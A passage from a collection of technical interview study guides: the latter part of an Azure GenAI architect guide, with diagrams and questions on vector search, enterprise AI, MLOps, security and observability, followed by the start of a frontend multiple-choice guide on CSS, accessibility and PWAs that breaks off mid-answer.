    style VDB fill:#1e3a5f,color:#fff
    style Embedding fill:#14532d,color:#fff
```

### Vector DB Comparison

| Feature | Azure AI Search | Pinecone | Weaviate | Qdrant | Chroma |
|---|---|---|---|---|---|
| **Hybrid Search** | ✅ (BM25+Vector) | ✅ | ✅ | ✅ | ❌ |
| **Managed** | ✅ Azure | ✅ Cloud | Self/Cloud | Self/Cloud | Local/Self |
| **Filtering** | ✅ | ✅ | ✅ | ✅ | Basic |
| **Scale** | Enterprise | Very High | High | High | Dev/Prototype |
| **Azure Native** | ✅ | ❌ | ❌ | ❌ | ❌ |
| **Graph support** | ❌ | ❌ | ✅ | ❌ | ❌ |

### Core Concepts
- **ANN algorithms** – HNSW (Hierarchical Navigable Small World), IVF, Product Quantization
- **Similarity metrics** – Cosine similarity, Dot product, Euclidean distance
- **Indexing strategies** – HNSW parameters (ef, M), index vs query time tradeoff
- **Metadata filtering** – pre-filtering vs post-filtering performance impact
- **Sparse + Dense (Hybrid)** – BM25 for keyword, HNSW for semantic; RRF fusion
- **Namespace/Collection isolation** – multi-tenancy in vector DBs

### Key Interview Questions
- Explain **HNSW** and why it's preferred for vector search at scale.
- What is **Hybrid Search** and how does **Reciprocal Rank Fusion (RRF)** work?
- How do you handle **multi-tenancy** in a vector database?
- Why is **cosine similarity** commonly used for text embeddings?
- How do you choose the right **chunk size** and **embedding model**?

---

## 10. Enterprise AI Architecture

### Enterprise GenAI Reference Architecture

```mermaid
graph TB
    subgraph Users["👤 Users & Clients"]
        WebApp["Web Application"]
        MobileApp["Mobile App"]
        EnterpriseApp["Enterprise Apps\n(SAP, ServiceNow)"]
    end

    subgraph Gateway["🔐 API Gateway Layer"]
        APIM["Azure API Management\nRate Limiting | Auth | Logging"]
        WAF["Azure WAF / Front Door\nDDoS Protection"]
    end

    subgraph AI_Platform["🧠 AI Platform"]
        Orchestration["AI Orchestration Service\nLangChain / LangGraph / Custom"]
        AOAI["Azure OpenAI\nGPT-4o | Embeddings"]
        AgentRuntime["Agent Runtime\nMulti-Agent Coordination"]
    end

    subgraph Data["📊 Data Layer"]
        VectorDB["Azure AI Search\n(Vector + Keyword)"]
        DocIntel["Azure AI Document Intelligence\nPDF, Forms, Invoices"]
        AzureStorage["Azure Data Lake / Blob Storage\nRaw Documents"]
        CosmosDB["Cosmos DB\nConversation History"]
    end

    subgraph Security["🔒 Security"]
        EntraID2["Microsoft Entra ID\nSSO / OAuth 2.0"]
        KeyVault2["Azure Key Vault\nSecrets Management"]
        PrivateLink["Private Link / VNet\nNetwork Isolation"]
    end

    subgraph Observability["📈 Observability"]
        AppInsights["Application Insights\n+ Log Analytics"]
        OTel["OpenTelemetry\nDistributed Tracing"]
        Grafana["Grafana / Dashboards"]
    end

    Users --> WAF --> APIM
    APIM --> EntraID2
    APIM --> Orchestration
    Orchestration --> AOAI
    Orchestration --> AgentRuntime
    Orchestration --> VectorDB
    Orchestration --> CosmosDB
    DocIntel --> AzureStorage --> VectorDB
    APIM --> KeyVault2
    AI_Platform --> OTel --> AppInsights --> Grafana

    style AI_Platform fill:#1e40af,color:#fff
    style Security fill:#7f1d1d,color:#fff
    style Observability fill:#14532d,color:#fff
```

### Core Concepts
- **AI Platform vs AI Application** – platform as reusable infra, applications on top
- **Centralized vs federated AI** – governance model for enterprise
- **AI Gateway pattern** – centralized policy, token metering, audit logging
- **Data residency** – compliance requirements (GDPR, HIPAA) for AI workloads
- **Shared AI infrastructure** – model endpoint sharing across teams
- **Enterprise integration** – SharePoint, ServiceNow, SAP connectors

### Key Interview Questions
- Design an **enterprise RAG platform** for 10 teams with different data sources.
- How do you implement **cost governance** for Azure OpenAI across teams?
- How would you architect **multi-region AI deployment** for high availability?
- What is the **AI Gateway pattern** and what problems does it solve?
- How do you handle **data privacy** when sending enterprise data to LLMs?

---

## 11. MLOps & LLMOps

### MLOps vs LLMOps

```mermaid
graph LR
    subgraph MLOps["MLOps (Traditional ML)"]
        D1["Data Collection"] --> D2["Feature Engineering"]
        D2 --> D3["Model Training"]
        D3 --> D4["Model Evaluation\n(Accuracy, F1, AUC)"]
        D4 --> D5["Model Registry\n(MLflow)"]
        D5 --> D6["Deployment\n(Batch / Real-time)"]
        D6 --> D7["Monitoring\n(Data drift, Model drift)"]
        D7 -->|Retrain trigger| D3
    end

    subgraph LLMOps["LLMOps (LLM-specific)"]
        L1["Prompt Engineering\n/ Fine-tuning"] --> L2["LLM Evaluation\n(RAGAS, G-Eval, Human)"]
        L2 --> L3["Prompt Registry\n(LangSmith / PromptFlow)"]
        L3 --> L4["A/B Testing\nLLM Experiments"]
        L4 --> L5["Deployment\n(Azure OpenAI / vLLM)"]
        L5 --> L6["Monitoring\nHallucination, Latency\nCost per query"]
        L6 -->|Drift detected| L1
    end

    style MLOps fill:#1e3a5f,color:#fff
    style LLMOps fill:#14532d,color:#fff
```

### Core Concepts
- **CI/CD for ML** – automated training, evaluation, and deployment pipelines
- **Model Registry** – MLflow model registry, Azure ML model registry
- **Feature Store** – centralized feature management (Feast, Azure ML Feature Store)
- **Data versioning** – DVC (Data Version Control)
- **LLM evaluation** – RAGAS, G-Eval, human eval, automated eval pipelines
- **LLM monitoring** – token usage, latency P99, hallucination rate, cost tracking
- **Prompt versioning** – LangSmith, Azure PromptFlow, MLflow

### Key Interview Questions
- What is the difference between **MLOps and LLMOps**?
- How do you set up a **CI/CD pipeline for LLM applications**?
- What metrics do you monitor for **LLMs in production**?
- How do you **version prompts** and manage prompt drift?
- Explain **A/B testing** for LLM applications.

---

## 12. AI Pipelines (MLflow, Kubeflow, Airflow)

### Pipeline Tool Comparison

```mermaid
graph TD
    Pipelines["AI Pipeline Orchestration"] --> Airflow["Apache Airflow\nGeneral-purpose DAG orchestrator\nData pipelines, ETL, Schedules"]
    Pipelines --> Kubeflow["Kubeflow Pipelines\nML-specific on Kubernetes\nTraining + Serving pipelines"]
    Pipelines --> MLflow["MLflow\nExperiment tracking\nModel registry, Serving"]
    Pipelines --> AzureML["Azure ML Pipelines\nAzure-native ML workflow\nManaged compute, AutoML"]
    Pipelines --> Prefect["Prefect\nModern Airflow alternative\nPython-native, dynamic DAGs"]

    Airflow --> ETL["ETL / ELT\nData ingestion\nScheduled jobs"]
    Kubeflow --> Training["Distributed Training\nHyperparameter tuning\nKFServing"]
    MLflow --> Experiments["Experiment Tracking\nMetrics, Params, Artifacts\nModel versioning"]
    AzureML --> Managed["Managed Infra\nAzure integration\nResponsible AI"]

    style Pipelines fill:#0f172a,color:#fff
```

### Core Concepts
- **MLflow** – tracking (experiments, runs, params, metrics), model registry, serving
- **Kubeflow Pipelines** – containerized ML steps, Argo Workflows underneath
- **Airflow DAGs** – directed acyclic graphs, operators, hooks, XComs
- **Azure ML Pipelines** – PipelineJob, component-based design
- **Pipeline triggers** – schedule, event-driven (new data), API trigger

### Key Interview Questions
- How would you set up an **end-to-end ML pipeline** using Azure ML?
- Explain **MLflow tracking** – what do you log and why?
- When would you choose **Kubeflow over Airflow**?
- How do you implement **retraining triggers** in a production ML system?
- How do you manage **pipeline dependencies** and artifacts across steps?

---

## 13. Microservices & Containerization

### AI Microservices Architecture

```mermaid
graph TB
    Client2["Client"] --> IG["Ingress / API Gateway\n(Nginx / Azure APIM)"]

    IG --> IngestSvc["Document Ingestion Service\n(FastAPI + Celery)"]
    IG --> QuerySvc["Query / Chat Service\n(FastAPI + LangChain)"]
    IG --> AgentSvc["Agent Orchestration Service\n(LangGraph)"]
    IG --> AuthSvc["Auth Service\n(OAuth2 / JWT)"]

    IngestSvc --> Queue["Message Queue\n(Azure Service Bus)"]
    Queue --> EmbedWorker["Embedding Worker\n(Background job)"]
    EmbedWorker --> VDB2["Vector DB\n(Azure AI Search)"]

    QuerySvc --> VDB2
    QuerySvc --> LLM2["Azure OpenAI"]
    AgentSvc --> LLM2

    subgraph K8s["☸️ Kubernetes Cluster"]
        IngestSvc
        QuerySvc
        AgentSvc
        AuthSvc
        EmbedWorker
    end

    style K8s fill:#326ce5,color:#fff
    style IG fill:#e11d48,color:#fff
```

### Core Concepts
- **Docker** – Dockerfile best practices, multi-stage builds, layer caching
- **Kubernetes** – Deployments, Services, Ingress, ConfigMaps, Secrets, HPA
- **Helm charts** – templating K8s manifests, release management
- **Service mesh** – Istio, Linkerd for mTLS, observability, traffic management
- **Sidecar pattern** – logging, tracing, auth proxy alongside app containers
- **Azure Kubernetes Service (AKS)** – managed K8s, KEDA for event-driven scaling
- **Resource requests/limits** – CPU/GPU scheduling for AI workloads

### Key Interview Questions
- How do you **containerize an AI application** using Docker best practices?
- Explain **Kubernetes HPA** vs **KEDA** for scaling AI workloads.
- How do you manage **GPU resources** in a Kubernetes cluster for LLM inference?
- What is a **service mesh** and when would you add one to an AI platform?
- How do you implement **blue-green deployment** for an LLM service?

---

## 14. Security – OAuth, JWT, IAM

### OAuth 2.0 / OIDC Flow for AI APIs

```mermaid
sequenceDiagram
    participant User
    participant App as Client App
    participant EntraID as Microsoft Entra ID
    participant APIM as API Management
    participant AOAI as Azure OpenAI

    User->>App: Login request
    App->>EntraID: Authorization Request (client_id, scope)
    EntraID->>User: Login page
    User->>EntraID: Credentials
    EntraID->>App: Authorization Code
    App->>EntraID: Exchange code for tokens
    EntraID->>App: Access Token (JWT) + Refresh Token
    App->>APIM: API Request + Bearer Token
    APIM->>APIM: Validate JWT (signature, exp, audience)
    APIM->>AOAI: Forwarded request (managed identity)
    AOAI->>APIM: Response
    APIM->>App: Response
    App->>User: Display result
```

### Core Concepts
- **OAuth 2.0 grant types** – Authorization Code, Client Credentials, Device Flow
- **JWT structure** – Header (alg), Payload (claims: sub, exp, aud, iss), Signature
- **RBAC vs ABAC** – Role-based vs Attribute-based access control
- **Azure Managed Identity** – system-assigned vs user-assigned; no secrets management
- **Azure RBAC** – built-in roles (Owner, Contributor, Reader), custom roles
- **API Key management** – rotation, vault storage, never in code
- **Zero Trust** – verify explicitly, least privilege, assume breach

### Key Interview Questions
- Explain the **OAuth 2.0 Authorization Code flow** step by step.
- What is inside a **JWT token**? How do you validate it?
- What is **Azure Managed Identity** and why is it preferred over API keys?
- How do you implement **RBAC** for an AI platform with multiple tenants?
- What is the difference between **authentication and authorization**?

---

## 15. Observability – ELK & OpenTelemetry

### Observability Stack for AI Systems

```mermaid
graph LR
    subgraph Apps["AI Applications"]
        App1["Chat Service"]
        App2["Agent Service"]
        App3["Embedding Worker"]
    end

    subgraph OTel_Layer["OpenTelemetry SDK"]
        Traces["Distributed Traces\n(Span: LLM call, retrieval, tool use)"]
        Metrics["Metrics\n(token count, latency, error rate)"]
        Logs["Structured Logs\n(JSON format)"]
    end

    subgraph Backends["Observability Backends"]
        Jaeger["Jaeger / Zipkin\n(Trace visualization)"]
        Prometheus["Prometheus\n(Metrics storage)"]
        ELK["ELK Stack\nElasticsearch + Logstash + Kibana"]
        AppInsights2["Azure Application Insights\n(Azure-native)"]
    end

    Apps --> OTel_Layer
    Traces --> Jaeger
    Traces --> AppInsights2
    Metrics --> Prometheus
    Logs --> ELK
    Metrics --> AppInsights2
    Logs --> AppInsights2

    style OTel_Layer fill:#0c4a6e,color:#fff
    style Backends fill:#1c1917,color:#fff
```

### LLM-Specific Observability Metrics

| Category | Metric | Why It Matters |
|---|---|---|
| **Performance** | P50/P99 latency | User experience SLA |
| **Cost** | Tokens per request | Budget control |
| **Quality** | Hallucination rate | Trust and safety |
| **Reliability** | Error rate, timeouts | Uptime |
| **Usage** | Requests per model | Capacity planning |
| **RAG** | Retrieval precision/recall | RAG quality |

### Core Concepts
- **Three pillars of observability** – Logs, Metrics, Traces
- **OpenTelemetry** – vendor-neutral OTLP protocol, auto-instrumentation
- **Distributed tracing** – trace ID, span ID, parent-child relationships
- **ELK Stack** – Elasticsearch (search/store), Logstash (ingest/transform), Kibana (visualize)
- **Azure Monitor + Application Insights** – Azure-native observability
- **Alerting** – threshold-based, anomaly detection, SLO-based alerts

### Key Interview Questions
- What are the **three pillars of observability** and how do they apply to AI systems?
- How do you trace an **LLM call end-to-end** using OpenTelemetry?
- What **LLM-specific metrics** would you add to a standard observability stack?
- How does the **ELK stack** differ from Azure Monitor for log management?
- How do you set up **alerts** for hallucination rate or high token cost?

---

## 16. Data Engineering – PySpark & Azure Data

### Azure Data Architecture for AI

```mermaid
graph LR
    Sources["Data Sources\nCRM | ERP | SharePoint\nAPIs | IoT | Files"] --> ADLS["Azure Data Lake Storage Gen2\n(Raw / Bronze layer)"]
    ADLS --> ADF["Azure Data Factory\n(Ingestion + Orchestration)"]
    ADF --> Databricks["Azure Databricks + PySpark\n(Silver: Clean, Transform)"]
    Databricks --> Gold["Gold Layer\nAzure Synapse / Delta Tables\n(Analytics-ready)"]
    Gold --> DocIntel2["Azure AI Document Intelligence\n(Unstructured data processing)"]
    DocIntel2 --> VDB3["Azure AI Search\n(Vector DB for RAG)"]
    Gold --> AOAI2["Azure OpenAI\n(Batch inference)"]

    style Databricks fill:#e2211c,color:#fff
    style VDB3 fill:#0078D4,color:#fff
```

### Core Concepts
- **Medallion architecture** – Bronze (raw), Silver (cleaned), Gold (aggregated/analytics)
- **PySpark fundamentals** – RDD vs DataFrame vs Dataset, lazy evaluation, DAG
- **Delta Lake** – ACID transactions, time travel, schema evolution on data lakes
- **Azure Data Factory** – pipelines, linked services, data flows, triggers
- **Azure Databricks** – clusters, notebooks, MLflow integration, Unity Catalog
- **Data partitioning** – partition pruning, broadcast joins in Spark
- **Streaming vs batch** – structured streaming, Event Hubs, Kafka

### Key Interview Questions
- Explain the **Medallion architecture** and how it supports AI workloads.
- What is the difference between **RDD and DataFrame** in Spark?
- How does **Delta Lake** add ACID compliance to a data lake?
- How would you process **10TB of PDFs** for RAG ingestion using PySpark?
- How do you optimize a **slow PySpark job**?

---

## 17. Azure AI Services

### Azure AI Services Landscape

```mermaid
mindmap
  root((Azure AI Services))
    Azure OpenAI
      GPT-4o
      Embeddings
      DALL-E
      Whisper
    Azure AI Search
      Vector Search
      Semantic Ranking
      Hybrid Search
      Integrated Vectorization
    Azure AI Document Intelligence
      Layout analysis
      Form / Invoice extraction
      Custom models
    Azure AI Vision
      OCR
      Object detection
      Image analysis
    Azure AI Speech
      Speech-to-Text
      Text-to-Speech
      Real-time transcription
    Azure AI Language
      Sentiment analysis
      NER
      Question answering
    Azure AI Content Safety
      Text moderation
      Image moderation
      Jailbreak detection
```

### Core Concepts
- **Azure AI Document Intelligence** – layout, general document, prebuilt models (invoice, receipt), custom model training
- **Azure AI Search** – index schema, skillsets (AI enrichment), semantic ranker, integrated vectorization
- **Integrated vectorization** – auto-chunking and embedding during indexing via skillsets
- **Azure AI Content Safety** – content filtering categories (hate, violence, self-harm, sexual)

### Key Interview Questions
- How does **Azure AI Document Intelligence** process a complex PDF with tables?
- Explain **Azure AI Search's integrated vectorization** feature.
- What is **semantic ranker** in Azure AI Search and how does it differ from vector search?
- How would you build a **multi-modal RAG** using Azure AI Vision + Azure AI Search?

---

## 18. AI Governance & Responsible AI

### Responsible AI Framework

```mermaid
graph TD
    RAI["Microsoft Responsible AI Principles"] --> Fair["Fairness\nBias detection\nDemographic parity"]
    RAI --> Reliable["Reliability & Safety\nRobustness testing\nFailsafe mechanisms"]
    RAI --> Privacy["Privacy & Security\nData minimization\nDifferential privacy"]
    RAI --> Inclusive["Inclusiveness\nAccessibility\nMultilingual support"]
    RAI --> Transparent["Transparency\nExplainability\nModel cards"]
    RAI --> Accountable["Accountability\nHuman oversight\nAudit trails"]

    style RAI fill:#0078D4,color:#fff
```

### Core Concepts
- **AI Governance** – policies, standards, model inventories, risk classification
- **Model cards** – documentation of model capabilities, limitations, intended use
- **Bias & fairness** – demographic parity, equal opportunity, disparate impact
- **Explainability** – SHAP, LIME for traditional ML; chain-of-thought for LLMs
- **Red teaming** – adversarial testing, jailbreak attempts, prompt injection
- **Data privacy** – PII detection, data masking before sending to LLMs
- **AI Act (EU)** – risk categories (unacceptable, high, limited, minimal risk)

### Key Interview Questions
- What are Microsoft's **Responsible AI principles**? Give examples of each.
- How do you implement **PII detection** before sending data to Azure OpenAI?
- What is **AI red teaming** and how do you set it up?
- How would you classify an AI system under **EU AI Act risk categories**?
- How do you create and maintain a **model card**?

---

## 19. System Design – End-to-End Scenarios

### Scenario 1: Enterprise Document Q&A System

```mermaid
graph TB
    Upload["📤 Document Upload\n(SharePoint / API)"] --> DocIntel3["Azure AI Document Intelligence\n(Extract text, tables, structure)"]
    DocIntel3 --> Chunker["Intelligent Chunker\n(Semantic chunking)"]
    Chunker --> EmbedService["Embedding Service\n(text-embedding-3-large)"]
    EmbedService --> AISearch["Azure AI Search\n(Hybrid Index)"]

    User2["👤 User Query"] --> QueryProc["Query Processing\n(Rewriting, HyDE)"]
    QueryProc --> AISearch
    AISearch --> Reranker["Re-ranker\n(Semantic + Cohere)"]
    Reranker --> LLM3["Azure OpenAI GPT-4o\n(Answer generation)"]
    LLM3 --> CitationEngine["Citation Engine\n(Source attribution)"]
    CitationEngine --> Response["Grounded Response\n+ References"]

    style AISearch fill:#0078D4,color:#fff
    style LLM3 fill:#10b981,color:#fff
```

### Scenario 2: Autonomous AI Agent for IT Operations

```mermaid
graph TD
    Alert["🚨 Incident Alert\n(ServiceNow / PagerDuty)"] --> IncidentAgent["Incident Triage Agent\n(GPT-4o + LangGraph)"]

    IncidentAgent --> LogTool["🔍 Log Analysis Tool\n(Elasticsearch query)"]
    IncidentAgent --> MetricTool["📊 Metric Analysis Tool\n(Prometheus API)"]
    IncidentAgent --> KBTool["📚 Knowledge Base Tool\n(RAG on runbooks)"]
    IncidentAgent --> RemTool["🔧 Remediation Tool\n(Kubernetes / Azure API)"]

    LogTool --> IncidentAgent
    MetricTool --> IncidentAgent
    KBTool --> IncidentAgent

    IncidentAgent --> Decision{Confidence > 80%?}
    Decision -->|Yes| AutoRemediate["Auto-Remediate\n(restart pod, scale up)"]
    Decision -->|No| HumanApproval["Human Approval\n(Teams notification)"]
    HumanApproval --> ManualAction["Manual Action\nby engineer"]

    style IncidentAgent fill:#7c3aed,color:#fff
    style Decision fill:#f59e0b,color:#000
```

### Design Interview Framework

```mermaid
graph LR
    SDI["System Design\nInterview Framework"] --> Req["1. Requirements\nFunctional + Non-functional\nScale, Latency, Consistency"]
    SDI --> HL["2. High-Level Design\nMain components\nData flow diagram"]
    SDI --> DD["3. Deep Dive\nCritical components\nTradeoffs"]
    SDI --> Scale["4. Scale & Reliability\nHorizontal scaling\nCaching, CDN, replication"]
    SDI --> Ops["5. Operations\nMonitoring, alerting\nDeployment strategy"]

    style SDI fill:#0f172a,color:#fff
```

---

## 20. Behavioral & Leadership Questions

### STAR Method for Technical Leadership

| Component | What to Include |
|---|---|
| **S**ituation | Context, team size, constraints |
| **T**ask | Your specific responsibility |
| **A**ction | Technical decisions you made, tradeoffs |
| **R**esult | Quantified outcome (latency, cost, adoption) |

### Common Behavioral Topics

1. **Technical Leadership**
   - "Tell me about a time you led a complex AI architecture decision"
   - "How did you handle disagreement with stakeholders on a technical approach?"

2. **Customer Engagement**
   - "Describe a customer workshop you ran on AI/GenAI"
   - "How do you explain complex AI concepts to non-technical stakeholders?"

3. **Problem Solving**
   - "Describe a production AI incident and how you resolved it"
   - "How did you optimize a RAG pipeline that had poor retrieval quality?"

4. **Innovation**
   - "What GenAI trend do you think is most impactful for enterprise in the next 2 years?"
   - "How do you stay current with rapidly evolving AI technologies?"

5. **Governance & Ethics**
   - "How have you ensured responsible AI practices in a project?"
   - "How would you handle a request to use AI in a way you consider risky?"

---

## Quick Reference: Key Numbers to Know

| Topic | Key Numbers |
|---|---|
| GPT-4o context window | 128K tokens |
| text-embedding-3-large dimensions | 3072 (default) / reducible |
| Cosine similarity range | -1 to +1 (1 = identical) |
| HNSW construction param M | Typical: 16-64 |
| Azure OpenAI rate limits | Tokens per minute (TPM) & Requests per minute (RPM) |
| RAG Top-K typical range | 3-10 chunks |
| LoRA rank (r) typical values | 4, 8, 16, 32 |
| JWT expiry best practice | Access: 15min-1hr, Refresh: 7-30 days |

---

## Study Priority Roadmap

```mermaid
graph LR
    Week1["Week 1\n🔴 CRITICAL"] --> W1["Azure Cloud Architecture\nAzure OpenAI\nRAG Architecture\nPrompt Engineering"]
    Week2["Week 2\n🟠 HIGH"] --> W2["LangChain / LangGraph\nVector Databases\nAI Agents & MCP\nFine-Tuning"]
    Week3["Week 3\n🟡 MEDIUM"] --> W3["MLOps / LLMOps\nDocker / Kubernetes\nSecurity (OAuth, JWT)\nObservability"]
    Week4["Week 4\n🟢 POLISH"] --> W4["System Design Practice\nBehavioral Questions\nAI Governance\nEnterprise Scenarios"]

    style Week1 fill:#dc2626,color:#fff
    style Week2 fill:#ea580c,color:#fff
    style Week3 fill:#ca8a04,color:#fff
    style Week4 fill:#16a34a,color:#fff
```

---

*Last updated: June 2026 | Based on AI Architect / Azure GenAI Architect JD Analysis*


---

<a id="document-004"></a>
## Source: `deduplication_original_backup_20260705_012106\Description-Questions-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Frontend Interview MCQ — Complete Reference Guide

> Covers: CSS · Responsive Design · Accessibility · SPA vs MPA · PWA · CI/CD · Performance · CDN · Caching · API Patterns · System Design HLD Concepts

---

## Table of Contents

1. [CSS & Responsive Design](#1-css--responsive-design)
2. [Accessibility (WCAG / ARIA)](#2-accessibility-wcag--aria)
3. [SPA vs MPA](#3-spa-vs-mpa)
4. [PWA & Service Workers](#4-pwa--service-workers)
5. [CI/CD for Frontend](#5-cicd-for-frontend)
6. [Performance Optimization](#6-performance-optimization)
7. [API Design & Caching](#7-api-design--caching)
8. [System Design HLD Concepts](#8-system-design-hld-concepts)
9. [Critical Rendering Path](#9-critical-rendering-path)
10. [State Management](#10-state-management)

---

## 1. CSS & Responsive Design

### CSS Specificity — MCQ Set

**Q1: What is the output of the following CSS? Two rules target the same `<p>` element. Which color wins?**
```css
p.text { color: red; }         /* class + element */
#content p { color: blue; }    /* id + element */
```
- A) red — class selector has higher specificity
- B) **blue — ID selector (0,1,0,0) beats class+element (0,0,1,1)**
- C) Whichever is declared last
- D) It's indeterminate

**Answer: B**
Specificity is calculated as (inline, id, class, element) = (0,0,0,0). `#content p` = (0,1,0,1); `p.text` = (0,0,1,1). ID specificity (column 2) > class specificity (column 3). Blue wins.

---

**Q2: In CSS Flexbox, which property controls the alignment of flex items along the CROSS axis?**
- A) `justify-content`
- B) `flex-direction`
- C) **`align-items`**
- D) `flex-wrap`

**Answer: C**
`justify-content` aligns along the MAIN axis. `align-items` aligns along the CROSS axis (perpendicular to main). The main axis is set by `flex-direction` (default: row = horizontal).

---

**Q3: What does `box-sizing: border-box` change about the box model?**
- A) Removes the border from rendering
- B) Adds margin to the width calculation
- C) **Width and height include padding and border; margin is still outside**
- D) Makes the element position: absolute

**Answer: C**
Default (`content-box`): `width` = content only; padding and border are added on top. `border-box`: `width` and `height` INCLUDE padding and border. Makes layout math intuitive — a `width: 200px` box stays 200px wide even with padding.

---

**Q4: Which CSS property enables CSS Grid layout?**
- A) `display: flex`
- B) **`display: grid`**
- C) `position: grid`
- D) `grid-template: auto`

**Answer: B**
CSS Grid is enabled with `display: grid` on the container. Children become grid items automatically.

---

**Q5: What is the correct media query for a mobile-first approach targeting screens wider than 768px?**
- A) `@media (max-width: 768px) { ... }`
- B) `@media screen and (width: 768px) { ... }`
- C) **`@media (min-width: 768px) { ... }`**
- D) `@media (device-width: 768px) { ... }`

**Answer: C**
Mobile-first means base styles target mobile (no media query), then `min-width` breakpoints progressively add styles for larger screens. `max-width` is desktop-first (start from large, add restrictions for small).

---

**Q6: Which unit is relative to the root element's font size?**
- A) `em` (relative to parent element's font size)
- B) **`rem` (relative to `:root` / `html` element font size)**
- C) `vw` (relative to viewport width)
- D) `px` (absolute)

**Answer: B**
`rem` = root em. If `html { font-size: 16px }`, then `1.5rem = 24px` everywhere. `em` is relative to the immediate parent — can cascade unexpectedly. Use `rem` for consistent, scalable typography.

---

**Q7: What is CSS containment (`contain: layout style`)?**
- A) Prevents CSS animations on the element
- B) **Tells the browser the element's layout is independent from the rest of the page — enabling paint/layout optimizations**
- C) Applies container queries
- D) Isolates the element into a new stacking context

**Answer: B**
`contain: layout` tells the browser changes inside this element don't affect anything outside. The browser can skip re-laying out the whole page when only this component changes. Key performance optimization for large widget-heavy pages.

---

**Q8: What does the `will-change: transform` property do?**
- A) Prevents the transform property from working
- B) **Hints to the browser to promote the element to its own compositor layer, enabling GPU-accelerated transforms**
- C) Forces hardware rendering
- D) Disables CSS transitions

**Answer: B**
`will-change` hints to the browser that this property will change soon, allowing it to set up optimizations (GPU layer promotion) in advance. Use sparingly — each GPU layer uses memory.

---

### Responsive Design Concept Q&A

| Concept | Explanation |
|---|---|
| **Mobile-first** | Write base CSS for mobile; use `min-width` breakpoints to enhance for larger screens |
| **Fluid layouts** | Use `%`, `vw`, `fr` units instead of `px` so layout scales with viewport |
| **Responsive images** | `srcset` + `sizes` attributes let browser choose optimal image resolution for DPR and viewport |
| **Container Queries** | Style based on PARENT container width, not viewport — solves component-level responsiveness |
| **Viewport meta tag** | `<meta name="viewport" content="width=device-width, initial-scale=1">` — prevents mobile browser from zooming out to show desktop layout |

---

## 2. Accessibility (WCAG / ARIA)

### WCAG 2.1 Principles — POUR

```mermaid
flowchart TD
    POUR["WCAG 2.1 — Four Principles"] --> P["Perceivable\nAll content is available to the senses\nAlt text for images\nCaptions for video\nSufficient color contrast (4.5:1 AA)"]
    POUR --> O["Operable\nAll UI is navigable via keyboard\nSkip navigation links\nNo seizure-inducing content\nEnough time for interactions"]
    POUR --> U["Understandable\nContent is readable and predictable\nClear error messages\nConsistent navigation\nLanguage set on page: lang='en'"]
    POUR --> R["Robust\nContent works across browsers + assistive tech\nValid HTML\nARIA used correctly\nStatus messages use aria-live"]

    style P fill:#0078D4,color:#fff
    style O fill:#22c55e,color:#fff
    style U fill:#8b5cf6,color:#fff
    style R fill:#f59e0b,color:#fff
```

**Q9: What ARIA attribute announces dynamic content changes to screen readers?**
- A) `aria-label`
- B) `aria-described-by`
- C) **`aria-live`**
- D) `role="alert"`

**Answer: C**
`aria-live="polite"` announces content changes to screen readers after the current statement finishes. `aria-live="assertive"` interrupts the current announcement immediately (use for critical errors only). `role="alert"` implies `aria-live="assertive"` automatically.

---

**Q10: Which color contrast ratio does WCAG 2.1 AA require for normal body text?**
- A) 2:1
- B) 3:1
- C) **4.5:1**
- D) 7:1

**Answer: C**
WCAG 2.1 AA requires 4.5:1 for normal text. Large text (18pt+ or 14pt bold) requires 3:1. AAA level requires 7:1 for normal text. Tools: Colour Contrast Analyser, axe DevTools.

---

**Q11: When should you NOT add an `alt` attribute to an image?**
- A) When the image is decorative and provides no information — use `alt=""`
- B) When the image is an icon
- C) When the image has a caption
- D) Never — `alt` is always required

**Answer: A (with nuance)**
`alt` attribute is ALWAYS required (omitting it is invalid HTML). For decorative images, use `alt=""` — screen readers will skip it. For informative images, `alt` must describe the content. For icon buttons, `alt` or `aria-label` should describe the action, not "icon".

---

### ARIA Best Practices Table

| ARIA Usage | Correct | Incorrect |
|---|---|---|
| `aria-label` | Use when visible label is absent (`<button aria-label="Close dialog">X</button>`) | Use to replace visible text (creates confusion) |
| `aria-describedby` | Point to helper text ID (`aria-describedby="hint-1"`) | Used where `aria-labelledby` is needed |
| `aria-labelledby` | Composed label from multiple elements | Used for description (secondary info) |
| `role="button"` | Use ONLY when a non-button element must behave as button | Never add to `<button>` — it already has role |
| `aria-hidden` | Hide decorative elements from AT (`aria-hidden="true"`) | Applied to focusable elements |

---

## 3. SPA vs MPA

**Q12: A company's marketing site has 200 static pages (no personalization). Which rendering approach is most appropriate?**
- A) SPA (React with client-side routing)
- B) **SSG (Static Site Generation) — pre-built HTML served from CDN**
- C) SSR (Server-Side Rendering) with database queries per request
- D) MPA with server-side templates (PHP/EJS)

**Answer: B**
200 pages, no personalization = identical output for every user. SSG pre-builds all pages at deploy time; served from CDN. Ultra-fast, excellent SEO, zero server cost. SPA requires JS to build DOM (poor SEO), SSR wastes CPU regenerating identical pages.

---

**Q13: What is the main trade-off when choosing a Single Page Application over a Multi-Page Application?**
- A) SPAs can't handle complex UIs
- B) SPAs can't use REST APIs
- C) **SPAs have faster subsequent page transitions but slower initial load and poorer SEO without SSR**
- D) MPAs are always better for SEO

**Answer: C**
SPAs load a large JS bundle upfront — navigation then is instant (no server round-trip). MPAs do a server request per page — slower transition, but each page arrives as complete HTML (excellent SEO, no JS required). Hybrid (Next.js) combines both.

---

## 4. PWA & Service Workers

**Q14: What is the purpose of a Service Worker in a Progressive Web App?**
- A) To replace the app's JavaScript logic
- B) **To act as a network proxy, enabling offline caching, push notifications, and background sync**
- C) To improve CSS animation performance
- D) To handle server-side rendering

**Answer: B**
A Service Worker is a background script (separate thread, no DOM access) that intercepts all network requests. It can serve from cache when offline, push notifications to the device even when the app isn't open, and queue sync tasks for when connectivity returns.

---

**Q15: What is required in a `manifest.json` for a PWA to be installable (Add to Home Screen)?**
- A) `version` and `scripts` keys
- B) **`name`, `icons`, `start_url`, and `display: "standalone"`**
- C) `description` and `theme_color` only
- D) Nothing — any web app is installable

**Answer: B**
The minimum viable Web App Manifest needs: `name`, `icons` (minimum 192x192 + 512x512 PNG), `start_url`, and `display: "standalone"` (or `"fullscreen"`). `theme_color` and `background_color` are recommended but not required.

---

**Q16: Which Service Worker caching strategy is best for an app's JavaScript bundle files?**
- A) Network First — always fetch fresh JS
- B) **Cache First — JS bundles are content-hashed (fingerprinted); safe to serve forever from cache**
- C) Network Only — never cache JS
- D) Stale-While-Revalidate — serve stale and update in background

**Answer: B**
